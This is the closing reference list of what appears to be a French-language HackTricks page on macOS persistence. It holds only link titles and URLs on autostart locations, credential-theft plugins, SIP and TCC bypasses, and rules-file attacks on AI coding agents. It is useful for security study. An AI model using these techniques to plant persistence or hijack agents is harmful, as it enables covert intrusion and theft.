- [30] [Vol de credentials persistant avec Authorization Plugins (SpecterOps)](https://posts.specterops.io/persistent-credential-theft-with-authorization-plugins-d17b34719d65)
- [31] [Au-delà des bons vieux LaunchAgents - 30 - le fichier de configuration man - man.conf](https://theevilbit.github.io/beyond/beyond_0030/)
- [32] [Au-delà des bons vieux LaunchAgents - 25 - modules Apache2](https://theevilbit.github.io/beyond/beyond_0025/)
- [33] [Au-delà des bons vieux LaunchAgents - 31 - framework d’audit BSM](https://theevilbit.github.io/beyond/beyond_0031/)
- [34] [Au-delà des bons vieux LaunchAgents - 23 - emond, le démon de surveillance des événements](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [Au-delà des bons vieux LaunchAgents - 29 - amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [Au-delà des bons vieux LaunchAgents - 15 - xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [Au-delà des bons vieux LaunchAgents - 10 - fichiers de script d’application](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [Au-delà des bons vieux LaunchAgents - 32 - plug-ins de vignettes du Dock](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [Au-delà des bons vieux LaunchAgents - 33 - widgets](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [Au-delà des bons vieux LaunchAgents - 34 - tâches de démarrage launchd](https://theevilbit.github.io/beyond/beyond_0034/)
- [41] [Au-delà des bons vieux LaunchAgents - 35 - persistance via la NVRAM (apple-trusted-trampoline)](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [Utiliser le courrier électronique pour assurer la persistance sur OS X (n00py)](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Modification suspecte du plist de règles Apple Mail (Elastic)](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [Profils malveillants : l’une des menaces les plus sérieuses pour les Mac (Jamf)](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [L’art des malwares Mac Vol.1 - Ch.0x2 Persistance (dyld)](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [Analyse de CVE-2024-44243, un contournement de SIP de macOS via les extensions du noyau (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [RCE et exfiltration de jetons API via les fichiers de projet Claude Code (CVE-2025-59536, Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [Nouvelle vulnérabilité dans GitHub Copilot et Cursor - porte dérobée dans un fichier de règles (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome - Méthodes d’installation alternatives (extensions externes)](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [Supprimer ExtensionInstallForcelist dans Chrome sur Mac (macsecurity.net)](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [Écrire des plug-ins Sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [Exploitation à distance de Mac via des schémas d’URL personnalisés (Objective-See)](https://objective-see.org/blog/blog_0x38.html)
- [53] [Deux astuces de persistance macOS exploitant des plug-ins (codecolorist)](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [Exemple minimal CoreMediaIO DAL (johnboiles)](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [Sploitlight : analyse d’une vulnérabilité TCC macOS basée sur Spotlight (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Documentation du module Python `site` (.pth / usercustomize / sitecustomize)](https://docs.python.org/3/library/site.html)
- [57] [De Spotlight à Apple Intelligence — exploiter un 0day pour voler les données qui alimentent l’IA de macOS](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829 — Fichiers de configuration de démarrage des packages](https://peps.python.org/pep-0829/)
- [59] [Documentation Python 3.15 de `site` — points d’entrée au démarrage](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit — PEP 829 et fichiers `.start`](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
